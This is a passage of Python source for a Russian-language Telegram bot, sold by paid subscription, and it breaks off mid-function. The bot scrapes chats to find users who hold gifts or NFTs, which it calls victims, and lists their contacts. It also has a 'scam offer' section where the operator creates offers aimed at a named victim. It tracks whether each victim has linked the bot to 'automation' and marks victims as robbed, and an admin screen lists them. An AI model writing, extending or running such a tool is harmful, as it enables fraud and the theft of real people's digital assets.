import asyncio
import datetime
import html
import time

from aiogram import Bot, Dispatcher, F
from aiogram.filters import CommandStart
from aiogram.fsm.context import FSMContext
from aiogram.fsm.state import State, StatesGroup
from aiogram.types import (
    CallbackQuery,
    InlineKeyboardButton,
    InlineKeyboardMarkup,
    Message,
)

from config import ADMIN_IDS, BOT_TOKEN, MAX_USER_LIMIT_PER_RUN
from db import (
    add_scam_victim,
    create_scam_offer,
    get_all_user_ids,
    get_recent_users,
    get_scam_offers_by_scammer,
    get_scam_victims,
    get_scam_victims_for_scammer,
    get_setting,
    get_user_access_info,
    get_user_profile,
    grant_access,
    init_db,
    init_scam_tables,
    mark_victim_stolen,
    record_scan_stats,
    register_user,
    revoke_access,
    set_default_only_unique,
    set_setting,
)
from parser_worker import SESSION_LOCK, run_parser_task, validate_target_chat

dp = Dispatcher()
MAX_MSG_LEN = 3800
DEFAULT_PRICE_TEXT = "1 GRAM или 75 ⭐"
MAX_SCAN_DEPTH = 5000

ACTIVE_CANCEL_EVENTS: dict[int, asyncio.Event] = {}


class ParseWizard(StatesGroup):
    waiting_chat = State()
    waiting_max_users = State()
    waiting_scan_depth = State()
    waiting_gift_type = State()
    waiting_gift_cap = State()


class AdminWizard(StatesGroup):
    waiting_grant_user_id = State()
    waiting_grant_duration = State()
    waiting_revoke_user_id = State()
    waiting_admin_contact = State()
    waiting_access_price = State()
    waiting_broadcast_text = State()


class ScamWizard(StatesGroup):
    waiting_victim_username = State()
    waiting_language = State()
    waiting_price = State()


def _format_gift_range_label(min_gifts: int, max_gifts: int | None) -> str:
    if max_gifts is None:
        return "Любое (от 1)"
    if min_gifts > 1 and min_gifts != max_gifts:
        return f"{min_gifts}-{max_gifts} шт."
    return f"До {max_gifts} шт."


def _make_progress_bar(current: int, total: int, length: int = 10) -> str:
    if total <= 0:
        return "▱" * length
    ratio = max(0.0, min(1.0, current / total))
    filled = int(round(ratio * length))
    return ("▰" * filled) + ("▱" * (length - filled))


def _render_progress_text(
    chat_display: str,
    max_users: int,
    max_scan: int,
    only_unique: bool,
    min_gifts: int,
    max_gifts: int | None,
    checked: int,
    found_cnt: int,
    stage: str,
    in_queue: bool,
) -> str:
    bar = _make_progress_bar(checked, max_scan, length=10)
    pct = int(min(100, round((checked / max_scan) * 100))) if max_scan > 0 else 0
    mode_label = "<code>Только NFT</code>" if only_unique else "<code>Все подарки</code>"
    range_label = f"<code>{html.escape(_format_gift_range_label(min_gifts, max_gifts))}</code>"
    queue_line = "\n⏳ Очередь: <code>ожидание слота</code>" if in_queue else ""

    return (
        f"⚡ <b>ПОИСК В ПРОЦЕССЕ</b>\n"
        f"<blockquote>"
        f"💬 Чат: <code>{html.escape(chat_display)}</code>\n"
        f"🎯 Найдено: <code>{found_cnt}/{max_users}</code>\n"
        f"🔍 Проверено: <code>{checked}/{max_scan}</code> (<code>{pct}%</code>)\n"
        f"💎 Тип: {mode_label}\n"
        f"🔢 Подарков: {range_label}\n"
        f"🛰 Этап: <code>{html.escape(stage)}</code>{queue_line}\n"
        f"<code>{bar}</code>"
        f"</blockquote>"
    )


def stop_parse_kb() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup(
        inline_keyboard=[
            [InlineKeyboardButton(text="⏹ Остановить парсинг", callback_data="parse:stop")]
        ]
    )


async def get_admin_contact_html() -> str:
    raw = (await get_setting("admin_contact", "")).strip()
    if raw:
        cleaned = raw.lstrip("@")
        if raw.startswith("http://") or raw.startswith("https://") or raw.startswith("t.me/"):
            href = raw if raw.startswith("http") else f"https://{raw}"
            return f"<a href=\"{html.escape(href)}\">{html.escape(raw)}</a>"
        return f"@{html.escape(cleaned)}"

    first_admin = next(iter(ADMIN_IDS), None)
    if first_admin is not None:
        return f"<a href=\"tg://user?id={first_admin}\">Администратор</a> (<code>{first_admin}</code>)"
    return "не указан"


async def get_price_html() -> str:
    raw = (await get_setting("access_price", DEFAULT_PRICE_TEXT)).strip()
    if not raw:
        raw = DEFAULT_PRICE_TEXT
    return f"<code>{html.escape(raw)}</code>"


async def show_screen(
    call: CallbackQuery,
    text: str,
    reply_markup: InlineKeyboardMarkup | None = None,
    parse_mode: str | None = "HTML",
) -> None:
    msg = call.message
    if msg is None:
        return
    if getattr(msg, "text", None):
        try:
            await msg.edit_text(
                text=text,
                reply_markup=reply_markup,
                parse_mode=parse_mode,
                disable_web_page_preview=True,
            )
            return
        except Exception:
            pass
    await msg.answer(
        text=text,
        reply_markup=reply_markup,
        parse_mode=parse_mode,
        disable_web_page_preview=True,
    )


async def format_access_status(user_id: int) -> tuple[bool, str]:
    if user_id in ADMIN_IDS:
        return True, "👑 Администратор"

    allowed, access_until = await get_user_access_info(user_id)
    if not allowed:
        if access_until > 0:
            return False, "⌛ Срок истёк"
        return False, "🔒 Нет доступа"

    if access_until == -1:
        return True, "♾ Навсегда"

    dt = datetime.datetime.fromtimestamp(access_until).strftime("%d.%m.%Y %H:%M")
    return True, f"✅ До <code>{dt}</code>"


def _format_user_block(idx: int, item: dict) -> str:
    uid = item.get("user_id")
    username = item.get("username")
    first_name = html.escape(item.get("first_name") or "")
    last_name = html.escape(item.get("last_name") or "")
    full_name = " ".join(part for part in (first_name, last_name) if part).strip() or "Без имени"

    contact_part = (
        f"@{html.escape(username)} · <a href=\"tg://user?id={uid}\">{full_name}</a>"
        if username
        else f"<a href=\"tg://user?id={uid}\">{full_name}</a>"
    )

    gifts = item.get("gifts", [])
    gifts_count = item.get("gifts_count", len(gifts))

    gift_lines: list[str] = []
    for g_idx, gift in enumerate(gifts, start=1):
        url = gift.get("url")
        title = html.escape(gift.get("title") or "Gift")
        num = gift.get("num")
        label = f"NFT #{g_idx}" if gift.get("is_unique_nft") else f"Gift #{g_idx}"
        if num is not None:
            label += f" №{num}"
        if url:
            gift_lines.append(f"  ▸ <a href=\"{html.escape(url)}\">{label}</a> — <code>{title}</code>")
        else:
            gift_lines.append(f"  ▸ <b>{label}</b> — <code>{title}</code>")

    gifts_block = "\n".join(gift_lines) if gift_lines else "  ▸ <i>Подарки скрыты</i>"

    return (
        f"<b>#{idx} · {contact_part}</b>\n"
        f"<blockquote>"
        f"🆔 Связь: <code>{uid}</code>\n"
        f"🎁 Подарков: <code>{gifts_count}</code>\n"
        f"{gifts_block}"
        f"</blockquote>"
    )


def build_result_messages(chat_display: str, result_payload: dict) -> list[str]:
    users = result_payload.get("users", [])
    checked = result_payload.get("checked_count", 0)
    stopped = bool(result_payload.get("stopped", False))
    total_gifts = sum(u.get("gifts_count", 0) for u in users)

    status_line = "\n🛑 Статус: <code>остановлено пользователем</code>" if stopped else ""
    title = "🛑 <b>ОТЧЁТ (ОСТАНОВЛЕНО)</b>" if stopped else "🎯 <b>ОТЧЁТ ПАРСЕРА</b>"

    header = (
        f"{title}\n"
        f"<blockquote>"
        f"💬 Чат: <code>{html.escape(chat_display)}</code>\n"
        f"🔍 Проверено: <code>{checked}</code>\n"
        f"👥 Найдено: <code>{len(users)}</code>\n"
        f"💎 Подарков: <code>{total_gifts}</code>{status_line}"
        f"</blockquote>"
    )

    if not users:
        note = (
            "Парсинг остановлен до того, как нашлись пользователи с подарками."
            if stopped
            else "Подходящих владельцев подарков в проверенной выборке не найдено.\nПопробуй увеличить глубину, поменять лимит «ДО» или выбрать активный чат."
        )
        return [f"{header}\n\n<blockquote>{note}</blockquote>"]

    chunks: list[str] = []
    current = header

    for idx, user_item in enumerate(users, start=1):
        block = _format_user_block(idx, user_item)
        candidate = f"{current}\n\n{block}"
        if len(candidate) > MAX_MSG_LEN:
            chunks.append(current)
            current = f"<b>📄 Продолжение отчёта</b>\n\n{block}"
        else:
            current = candidate

    chunks.append(current)
    return chunks


def main_menu_kb(is_admin: bool) -> InlineKeyboardMarkup:
    rows = [
        [InlineKeyboardButton(text="🚀 Запустить парсер", callback_data="parse:start")],
        [InlineKeyboardButton(text="💎 СКАМ-ОФФЕР", callback_data="scam:main")],
        [
            InlineKeyboardButton(text="👤 Профиль", callback_data="user:profile"),
            InlineKeyboardButton(text="⚙️ Настройки", callback_data="user:settings"),
        ],
        [InlineKeyboardButton(text="📖 Инфо и покупка", callback_data="user:info")],
    ]
    if is_admin:
        rows.append([InlineKeyboardButton(text="🛠 Админ-панель", callback_data="admin:home")])
    return InlineKeyboardMarkup(inline_keyboard=rows)


def back_home_kb() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup(
        inline_keyboard=[[InlineKeyboardButton(text="⬅️ В меню", callback_data="nav:home")]]
    )


def back_admin_kb() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup(
        inline_keyboard=[[InlineKeyboardButton(text="❌ Отмена", callback_data="admin:home")]]
    )


def settings_kb(only_unique: bool) -> InlineKeyboardMarkup:
    mode_label = (
        "💎 Фильтр: Только NFT"
        if only_unique
        else "🎁 Фильтр: Все подарки"
    )
    return InlineKeyboardMarkup(
        inline_keyboard=[
            [InlineKeyboardButton(text=mode_label, callback_data="settings:toggle_unique")],
            [InlineKeyboardButton(text="⬅️ В меню", callback_data="nav:home")],
        ]
    )


def admin_menu_kb() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup(
        inline_keyboard=[
            [
                InlineKeyboardButton(text="✅ Выдать доступ", callback_data="admin:grant"),
                InlineKeyboardButton(text="⛔ Забрать доступ", callback_data="admin:revoke"),
            ],
            [
                InlineKeyboardButton(text="👤 Контакт админа", callback_data="admin:contact"),
                InlineKeyboardButton(text="💰 Цена доступа", callback_data="admin:price"),
            ],
            [
                InlineKeyboardButton(text="📢 Рассылка", callback_data="admin:broadcast"),
                InlineKeyboardButton(text="📋 Пользователи", callback_data="admin:list"),
            ],
            [
                InlineKeyboardButton(text="💀 ЖЕРТВЫ", callback_data="admin:victims"),
            ],
            [InlineKeyboardButton(text="⬅️ В меню", callback_data="nav:home")],
        ]
    )


def grant_duration_kb() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup(
        inline_keyboard=[
            [
                InlineKeyboardButton(text="1 день", callback_data="dur:1"),
                InlineKeyboardButton(text="7 дней", callback_data="dur:7"),
            ],
            [
                InlineKeyboardButton(text="30 дней", callback_data="dur:30"),
                InlineKeyboardButton(text="♾ Навсегда", callback_data="dur:forever"),
            ],
            [InlineKeyboardButton(text="❌ Отмена", callback_data="admin:home")],
        ]
    )


def scan_depth_kb() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup(
        inline_keyboard=[
            [
                InlineKeyboardButton(text="⚡ 150", callback_data="depth:150"),
                InlineKeyboardButton(text="⚖️ 400", callback_data="depth:400"),
                InlineKeyboardButton(text="🔎 1000", callback_data="depth:1000"),
            ],
            [
                InlineKeyboardButton(text=f"🚀 Максимум ({MAX_SCAN_DEPTH})", callback_data=f"depth:{MAX_SCAN_DEPTH}"),
            ],
            [InlineKeyboardButton(text="❌ Отмена", callback_data="nav:home")],
        ]
    )


def gift_type_kb(default_only_unique: bool) -> InlineKeyboardMarkup:
    u_tag = " · авто" if default_only_unique else ""
    a_tag = " · авто" if not default_only_unique else ""
    return InlineKeyboardMarkup(
        inline_keyboard=[
            [InlineKeyboardButton(text=f"💎 Только NFT{u_tag}", callback_data="gtype:unique")],
            [InlineKeyboardButton(text=f"🎁 Все подарки{a_tag}", callback_data="gtype:all")],
            [InlineKeyboardButton(text="❌ Отмена", callback_data="nav:home")],
        ]
    )


def gift_cap_kb() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup(
        inline_keyboard=[
            [
                InlineKeyboardButton(text="1-2 шт.", callback_data="giftcap:1:2"),
                InlineKeyboardButton(text="До 3 шт.", callback_data="giftcap:1:3"),
            ],
            [
                InlineKeyboardButton(text="До 5 шт.", callback_data="giftcap:1:5"),
                InlineKeyboardButton(text="До 10 шт.", callback_data="giftcap:1:10"),
            ],
            [
                InlineKeyboardButton(text="🔹 Любое кол-во", callback_data="giftcap:1:0"),
            ],
            [InlineKeyboardButton(text="❌ Отмена", callback_data="nav:home")],
        ]
    )


# --- ОБЩИЕ РАЗДЕЛЫ ---
@dp.message(CommandStart())
async def cmd_start(message: Message, state: FSMContext) -> None:
    await state.clear()
    user = message.from_user
    if not user:
        return
    await register_user(user.id, user.username)
    admin_link = await get_admin_contact_html()
    price_html = await get_price_html()

    text = (
        f"✨ <b>NFT GIFT PARSER</b>\n"
        f"<blockquote>"
        f"Инструмент для быстрого поиска владельцев подарков и NFT\n"
        f"в Telegram-чатах с прямыми ссылками <code>t.me/nft/...</code>."
        f"</blockquote>\n"
        f"<b>📌 Что умеет бот:</b>\n"
        f"<blockquote>"
        f"▸ Проверяет участников и авторов сообщений в чате\n"
        f"▸ Находит открытые NFT-подарки или все подарки\n"
        f"▸ Фильтрует по количеству подарков у жертвы (от/до)\n"
        f"▸ Выдаёт юзернейм / ID для связи и ссылки на каждый NFT\n"
        f"▸ Показывает живой прогресс и умеет останавливаться по кнопке"
        f"</blockquote>\n"
        f"<b>💳 Условия доступа:</b>\n"
        f"<blockquote>"
        f"💰 Тариф: {price_html}\n"
        f"🛒 Покупка: {admin_link}\n"
        f"🆔 Твой ID: <code>{user.id}</code>"
        f"</blockquote>\n"
        f"Выбирай нужный раздел в меню ниже:"
    )
    await message.answer(
        text,
        parse_mode="HTML",
        disable_web_page_preview=True,
        reply_markup=main_menu_kb(user.id in ADMIN_IDS),
    )


@dp.callback_query(F.data == "nav:home")
async def cb_nav_home(call: CallbackQuery, state: FSMContext) -> None:
    await state.clear()
    uid = call.from_user.id
    admin_link = await get_admin_contact_html()
    price_html = await get_price_html()
    await show_screen(
        call,
        f"✨ <b>ГЛАВНОЕ МЕНЮ</b>\n"
        f"<blockquote>"
        f"💰 Цена: {price_html}\n"
        f"🛒 Контакт: {admin_link}"
        f"</blockquote>",
        reply_markup=main_menu_kb(uid in ADMIN_IDS),
    )
    await call.answer()


@dp.callback_query(F.data == "user:profile")
async def cb_user_profile(call: CallbackQuery) -> None:
    uid = call.from_user.id
    profile = await get_user_profile(uid)
    _, status_text = await format_access_status(uid)
    admin_link = await get_admin_contact_html()
    price_html = await get_price_html()
    uname = f"@{html.escape(profile['username'])}" if profile["username"] else "—"

    text = (
        f"👤 <b>ПРОФИЛЬ</b>\n"
        f"<blockquote>"
        f"Юзер: <code>{uname}</code>\n"
        f"ID: <code>{uid}</code>\n"
        f"Статус: {status_text}\n"
        f"Запусков: <code>{profile['scans_count']}</code>\n"
        f"Подарков найдено: <code>{profile['total_gifts_found']}</code>"
        f"</blockquote>\n"
        f"<blockquote>"
        f"💰 Цена: {price_html}\n"
        f"🛒 Связь с админом: {admin_link}"
        f"</blockquote>"
    )
    await show_screen(call, text, reply_markup=main_menu_kb(uid in ADMIN_IDS))
    await call.answer()


@dp.callback_query(F.data == "user:settings")
async def cb_user_settings(call: CallbackQuery) -> None:
    uid = call.from_user.id
    profile = await get_user_profile(uid)
    only_unique = profile["default_only_unique"]
    mode_txt = "<code>Только NFT</code>" if only_unique else "<code>Все подарки</code>"

    text = (
        f"⚙️ <b>НАСТРОЙКИ</b>\n"
        f"<blockquote>"
        f"Режим по умолчанию: {mode_txt}\n"
        f"Формат выдачи: <code>Текст + ссылки на NFT</code>"
        f"</blockquote>"
    )
    await show_screen(call, text, reply_markup=settings_kb(only_unique))
    await call.answer()


@dp.callback_query(F.data == "settings:toggle_unique")
async def cb_toggle_unique(call: CallbackQuery) -> None:
    uid = call.from_user.id
    profile = await get_user_profile(uid)
    new_val = not profile["default_only_unique"]
    await set_default_only_unique(uid, new_val)
    mode_txt = "<code>Только NFT</code>" if new_val else "<code>Все подарки</code>"

    text = (
        f"⚙️ <b>НАСТРОЙКИ СОХРАНЕНЫ</b>\n"
        f"<blockquote>"
        f"Режим по умолчанию: {mode_txt}\n"
        f"Формат выдачи: <code>Текст + ссылки на NFT</code>"
        f"</blockquote>"
    )
    await show_screen(call, text, reply_markup=settings_kb(new_val))
    await call.answer("Сохранено")


@dp.callback_query(F.data == "user:info")
async def cb_user_info(call: CallbackQuery) -> None:
    uid = call.from_user.id
    admin_link = await get_admin_contact_html()
    price_html = await get_price_html()
    text = (
        f"📖 <b>ИНФОРМАЦИЯ И ДОСТУП</b>\n"
        f"<blockquote>"
        f"1. Жми <b>«🚀 Запустить парсер»</b> и укажи живой чат.\n"
        f"2. Выбери число людей, глубину, тип и лимит подарков «ДО».\n"
        f"3. Получи список с контактами и ссылками на подарки."
        f"</blockquote>\n"
        f"<blockquote>"
        f"💰 Цена: {price_html}\n"
        f"🔑 Твой ID: <code>{uid}</code>\n"
        f"🛒 Покупка / вопросы: {admin_link}"
        f"</blockquote>"
    )
    await show_screen(call, text, reply_markup=main_menu_kb(uid in ADMIN_IDS))
    await call.answer()


# --- ПАРСЕР ---
@dp.callback_query(F.data == "parse:stop")
async def cb_parse_stop(call: CallbackQuery) -> None:
    uid = call.from_user.id
    ev = ACTIVE_CANCEL_EVENTS.get(uid)
    if ev and not ev.is_set():
        ev.set()
        await call.answer("Останавливаем парсинг...", show_alert=False)
    else:
        await call.answer("Активный запуск не найден", show_alert=False)


@dp.callback_query(F.data == "parse:start")
async def cb_parse_start(call: CallbackQuery, state: FSMContext) -> None:
    uid = call.from_user.id
    allowed, reason = await format_access_status(uid)
    if not allowed:
        admin_link = await get_admin_contact_html()
        price_html = await get_price_html()
        await show_screen(
            call,
            f"🔒 <b>ДОСТУП ЗАКРЫТ</b>\n"
            f"<blockquote>"
            f"Причина: {reason}\n"
            f"💰 Цена: {price_html}\n"
            f"Твой ID: <code>{uid}</code>\n"
            f"Купить доступ: {admin_link}"
            f"</blockquote>",
            reply_markup=main_menu_kb(uid in ADMIN_IDS),
        )
        await call.answer("Нет доступа", show_alert=True)
        return

    if uid in ACTIVE_CANCEL_EVENTS and not ACTIVE_CANCEL_EVENTS[uid].is_set():
        await call.answer("У вас уже запущен парсинг. Дождитесь завершения или нажмите «Остановить».", show_alert=True)
        return

    await state.set_state(ParseWizard.waiting_chat)
    await show_screen(
        call,
        "1️⃣ <b>Укажите цель</b>\n<blockquote>Отправь <code>@username</code>, ссылку или ID чата:</blockquote>",
        reply_markup=back_home_kb(),
    )
    await call.answer()


@dp.message(ParseWizard.waiting_chat)
async def step_chat(message: Message, state: FSMContext) -> None:
    raw_chat = (message.text or "").strip()
    wait_msg = await message.answer(
        "🔎 <b>Проверяем чат...</b>\n<blockquote>Убеждаемся, что чат существует и доступен.</blockquote>",
        parse_mode="HTML",
    )

    ok, normalized_chat, info_text = await validate_target_chat(raw_chat)
    if not ok:
        try:
            await wait_msg.edit_text(
                f"⚠️ <b>ЧАТ НЕ НАЙДЕН</b>\n"
                f"<blockquote>"
                f"{html.escape(info_text)}\n"
                f"Отправь корректный <code>@username</code>, ссылку или ID:"
                f"</blockquote>",
                parse_mode="HTML",
                reply_markup=back_home_kb(),
            )
        except Exception:
            await message.answer(
                f"⚠️ <b>ЧАТ НЕ НАЙДЕН</b>\n<blockquote>{html.escape(info_text)}</blockquote>",
                parse_mode="HTML",
                reply_markup=back_home_kb(),
            )
        return

    await state.update_data(
        target_chat=normalized_chat,
        chat_display=raw_chat,
        chat_title=info_text,
    )
    await state.set_state(ParseWizard.waiting_max_users)

    try:
        await wait_msg.edit_text(
            f"✅ Чат подтверждён: <b>{html.escape(info_text)}</b>\n\n"
            f"2️⃣ <b>Количество людей</b>\n"
            f"<blockquote>Сколько пользователей с подарками найти? (<code>1..{MAX_USER_LIMIT_PER_RUN}</code>)</blockquote>",
            parse_mode="HTML",
            reply_markup=back_home_kb(),
        )
    except Exception:
        await message.answer(
            f"2️⃣ <b>Количество людей</b>\n"
            f"<blockquote>Сколько пользователей с подарками найти? (<code>1..{MAX_USER_LIMIT_PER_RUN}</code>)</blockquote>",
            parse_mode="HTML",
            reply_markup=back_home_kb(),
        )


@dp.message(ParseWizard.waiting_max_users)
async def step_max_users(message: Message, state: FSMContext) -> None:
    raw_val = (message.text or "").strip().rstrip("\\").strip()
    if not raw_val.isdigit():
        await message.answer("<blockquote>Введи целое число.</blockquote>", parse_mode="HTML")
        return
    val = int(raw_val)
    if val < 1 or val > MAX_USER_LIMIT_PER_RUN:
        await message.answer(
            f"<blockquote>Укажи число от <code>1</code> до <code>{MAX_USER_LIMIT_PER_RUN}</code>.</blockquote>",
            parse_mode="HTML",
        )
        return

    await state.update_data(max_users=val)
    await state.set_state(ParseWizard.waiting_scan_depth)
    await message.answer(
        "3️⃣ <b>Глубина проверки</b>\n<blockquote>Сколько аккаунтов просканировать?</blockquote>",
        parse_mode="HTML",
        reply_markup=scan_depth_kb(),
    )


@dp.callback_query(ParseWizard.waiting_scan_depth, F.data.startswith("depth:"))
async def step_scan_depth(call: CallbackQuery, state: FSMContext) -> None:
    depth = int(call.data.split(":")[1])
    uid = call.from_user.id
    profile = await get_user_profile(uid)
    await state.update_data(max_candidates_scan=depth)
    await state.set_state(ParseWizard.waiting_gift_type)
    await show_screen(
        call,
        "4️⃣ <b>Тип подарков</b>\n<blockquote>Какие подарки учитывать при поиске?</blockquote>",
        reply_markup=gift_type_kb(profile["default_only_unique"]),
    )
    await call.answer()


@dp.callback_query(ParseWizard.waiting_gift_type, F.data.startswith("gtype:"))
async def step_gift_type(call: CallbackQuery, state: FSMContext) -> None:
    only_unique = call.data == "gtype:unique"
    await state.update_data(only_unique=only_unique)
    await state.set_state(ParseWizard.waiting_gift_cap)
    await show_screen(
        call,
        "5️⃣ <b>Лимит подарков у жертвы (ДО сколько штук)</b>\n"
        "<blockquote>Выбери диапазон/потолок кнопкой или введи число <code>N</code> (возьмём тех, у кого <code>1..N</code> подарков; <code>0</code> — любое кол-во):</blockquote>",
        reply_markup=gift_cap_kb(),
    )
    await call.answer()


async def _launch_parser(
    bot: Bot,
    state: FSMContext,
    uid: int,
    min_gifts: int,
    max_gifts: int | None,
    target_message: Message,
) -> None:
    allowed, reason = await format_access_status(uid)
    if not allowed:
        await state.clear()
        await target_message.answer(f"Доступ недоступен: {reason}")
        return

    if uid in ACTIVE_CANCEL_EVENTS and not ACTIVE_CANCEL_EVENTS[uid].is_set():
        await target_message.answer("Задача уже выполняется.")
        return

    data = await state.get_data()
    await state.clear()

    target_chat = data["target_chat"]
    chat_display = data.get("chat_display") or str(target_chat)
    max_users = data["max_users"]
    max_scan = data["max_candidates_scan"]
    only_unique = bool(data.get("only_unique", True))

    cancel_event = asyncio.Event()
    ACTIVE_CANCEL_EVENTS[uid] = cancel_event

    in_queue = SESSION_LOCK.locked()
    progress_msg = await target_message.answer(
        _render_progress_text(
            chat_display=chat_display,
            max_users=max_users,
            max_scan=max_scan,
            only_unique=only_unique,
            min_gifts=min_gifts,
            max_gifts=max_gifts,
            checked=0,
            found_cnt=0,
            stage="Поставлено в очередь" if in_queue else "Запускаем сессию",
            in_queue=in_queue,
        ),
        parse_mode="HTML",
        disable_web_page_preview=True,
        reply_markup=stop_parse_kb(),
    )

    last_edit_ts = 0.0

    async def on_progress(checked: int, total: int, found_cnt: int, target_cnt: int, stage: str) -> None:
        nonlocal last_edit_ts
        now = time.monotonic()
        if "Нашли" not in stage and (now - last_edit_ts) < 1.8:
            return
        last_edit_ts = now
        try:
            await progress_msg.edit_text(
                _render_progress_text(
                    chat_display=chat_display,
                    max_users=target_cnt,
                    max_scan=total,
                    only_unique=only_unique,
                    min_gifts=min_gifts,
                    max_gifts=max_gifts,
                    checked=checked,
                    found_cnt=found_cnt,
                    stage=stage,
                    in_queue=False,
                ),
                parse_mode="HTML",
                disable_web_page_preview=True,
                reply_markup=stop_parse_kb(),
            )
        except Exception:
            pass

    try:
        payload = await run_parser_task(
            target_chat=target_chat,
            max_users=max_users,
            max_candidates_scan=max_scan,
            only_unique_nft=only_unique,
            min_gifts=min_gifts,
            max_gifts=max_gifts,
            cancel_event=cancel_event,
            on_progress=on_progress,
        )
        found_users = payload.get("users", [])
        gifts_total = sum(u.get("gifts_count", 0) for u in found_users)
        await record_scan_stats(uid, gifts_total)

        try:
            await progress_msg.delete()
        except Exception:
            pass

        messages = build_result_messages(chat_display, payload)
        for text_chunk in messages:
            await bot.send_message(
                chat_id=uid,
                text=text_chunk,
                parse_mode="HTML",
                disable_web_page_preview=True,
            )

        await bot.send_message(
            chat_id=uid,
            text="<blockquote>Готово. Выбери следующее действие:</blockquote>",
            parse_mode="HTML",
            reply_markup=main_menu_kb(uid in ADMIN_IDS),
        )
    except Exception as err:
        print(f"[ERROR] Parser task for {uid}: {err}")
        try:
            await progress_msg.delete()
        except Exception:
            pass
        await bot.send_message(
            chat_id=uid,
            text=(
                "⚠️ <b>НЕ УДАЛОСЬ ЗАВЕРШИТЬ ПОИСК</b>\n"
                "<blockquote>"
                "Чат недоступен или Telegram временно ограничил запросы.\n"
                "Попробуй другой чат или повтори чуть позже."
                "</blockquote>"
            ),
            parse_mode="HTML",
            reply_markup=main_menu_kb(uid in ADMIN_IDS),
        )
    finally:
        ACTIVE_CANCEL_EVENTS.pop(uid, None)


@dp.callback_query(ParseWizard.waiting_gift_cap, F.data.startswith("giftcap:"))
async def step_gift_cap_cb(call: CallbackQuery, state: FSMContext, bot: Bot) -> None:
    parts = call.data.split(":")
    min_g = int(parts[1])
    max_g_raw = int(parts[2])
    max_g = None if max_g_raw <= 0 else max_g_raw
    await call.answer()
    if call.message is None:
        return
    await _launch_parser(
        bot=bot,
        state=state,
        uid=call.from_user.id,
        min_gifts=min_g,
        max_gifts=max_g,
        target_message=call.message,
    )


@dp.message(ParseWizard.waiting_gift_cap)
async def step_gift_cap_msg(message: Message, state: FSMContext, bot: Bot) -> None:
    if not message.from_user:
        return
    raw_val = (message.text or "").strip().rstrip("\\").strip()
    if not raw_val.isdigit():
        await message.answer(
            "<blockquote>Введи целое число: потолок «ДО» (например <code>3</code> или <code>5</code>), либо <code>0</code> — любое кол-во.</blockquote>",
            parse_mode="HTML",
        )
        return
    cap_val = int(raw_val)
    if cap_val < 0 or cap_val > 1000:
        await message.answer(
            "<blockquote>Укажи число от <code>0</code> до <code>1000</code>.</blockquote>",
            parse_mode="HTML",
        )
        return

    max_g = None if cap_val == 0 else cap_val
    await _launch_parser(
        bot=bot,
        state=state,
        uid=message.from_user.id,
        min_gifts=1,
        max_gifts=max_g,
        target_message=message,
    )


# ============================================================
# СКАМ-ОФФЕР
# ============================================================

@dp.callback_query(F.data == "scam:main")
async def cb_scam_main(call: CallbackQuery, state: FSMContext) -> None:
    await state.clear()
    text = (
        "💎 <b>СКАМ-ОФФЕР</b>\n"
        "<blockquote>"
        "🔥 <b>Бесплатный период: 1 день</b>\n\n"
        "Этот раздел — для работы с офферами. "
        "Укажи юз жертвы, язык и цену — оффер уйдёт в работу.\n\n"
        "📌 <b>Инструкция:</b>\n"
        "1️⃣ Нажми «Создать оффер»\n"
        "2️⃣ Введи @username жертвы\n"
        "3️⃣ Выбери язык скам-оффера\n"
        "4️⃣ Укажи цену\n"
        "5️⃣ Бот проверит доступ и запустит оффер\n\n"
        "⚠️ <b>Важно:</b> оффер работает только после того, "
        "как жертва подключит бота в автоматизацию. "
        "Проверить доступ можно в любой момент."
        "</blockquote>"
    )
    kb = InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="➕ Создать оффер", callback_data="scam:create")],
        [InlineKeyboardButton(text="🔍 Проверить доступ", callback_data="scam:check_access")],
        [InlineKeyboardButton(text="📋 Мои офферы", callback_data="scam:my_offers")],
        [InlineKeyboardButton(text="⬅️ В меню", callback_data="nav:home")],
    ])
    await show_screen(call, text, reply_markup=kb)
    await call.answer()


@dp.callback_query(F.data == "scam:check_access")
async def cb_scam_check_access(call: CallbackQuery) -> None:
    uid = call.from_user.id
    victims = await get_scam_victims_for_scammer(uid)
    if not victims:
        await show_screen(
            call,
            "🔍 <b>ПРОВЕРКА ДОСТУПА</b>\n"
            "<blockquote>"
            "❌ <b>Доступ ещё не полный.</b>\n\n"
            "Жертва пока не подключила бота в автоматизацию. "
            "Попроси её завершить настройку — после этого доступ откроется автоматически."
            "</blockquote>",
            reply_markup=InlineKeyboardMarkup(inline_keyboard=[
                [InlineKeyboardButton(text="🔄 Проверить снова", callback_data="scam:check_access")],
                [InlineKeyboardButton(text="⬅️ Назад", callback_data="scam:main")],
            ]),
        )
        await call.answer()
        return

    text = "🔍 <b>ПРОВЕРКА ДОСТУПА</b>\n<blockquote>"
    for v in victims[:5]:
        text += f"✅ @{v['username'] or v['user_id']} — доступ подтверждён\n"
    text += "</blockquote>"
    await show_screen(
        call, text,
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[
            [InlineKeyboardButton(text="⬅️ Назад", callback_data="scam:main")],
        ]),
    )
    await call.answer()


@dp.callback_query(F.data == "scam:create")
async def cb_scam_create(call: CallbackQuery, state: FSMContext) -> None:
    await state.set_state(ScamWizard.waiting_victim_username)
    await show_screen(
        call,
        "1️⃣ <b>ЮЗ ЖЕРТВЫ</b>\n"
        "<blockquote>Отправь @username или ID жертвы, на которую делаем оффер:</blockquote>",
        reply_markup=back_home_kb(),
    )
    await call.answer()


@dp.message(ScamWizard.waiting_victim_username)
async def scam_step_victim(message: Message, state: FSMContext) -> None:
    raw = (message.text or "").strip()
    if not raw:
        await message.answer("<blockquote>Введи @username или ID жертвы.</blockquote>", parse_mode="HTML")
        return
    await state.update_data(victim=raw)
    await state.set_state(ScamWizard.waiting_language)
    await message.answer(
        "2️⃣ <b>ЯЗЫК СКАМ-ОФФЕРА</b>\n"
        "<blockquote>Выбери язык, на котором будет общение с жертвой:</blockquote>",
        parse_mode="HTML",
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[
            [InlineKeyboardButton(text="🇷🇺 Русский", callback_data="lang:ru")],
            [InlineKeyboardButton(text="🇬🇧 English", callback_data="lang:en")],
            [InlineKeyboardButton(text="🇺🇦 Українська", callback_data="lang:ua")],
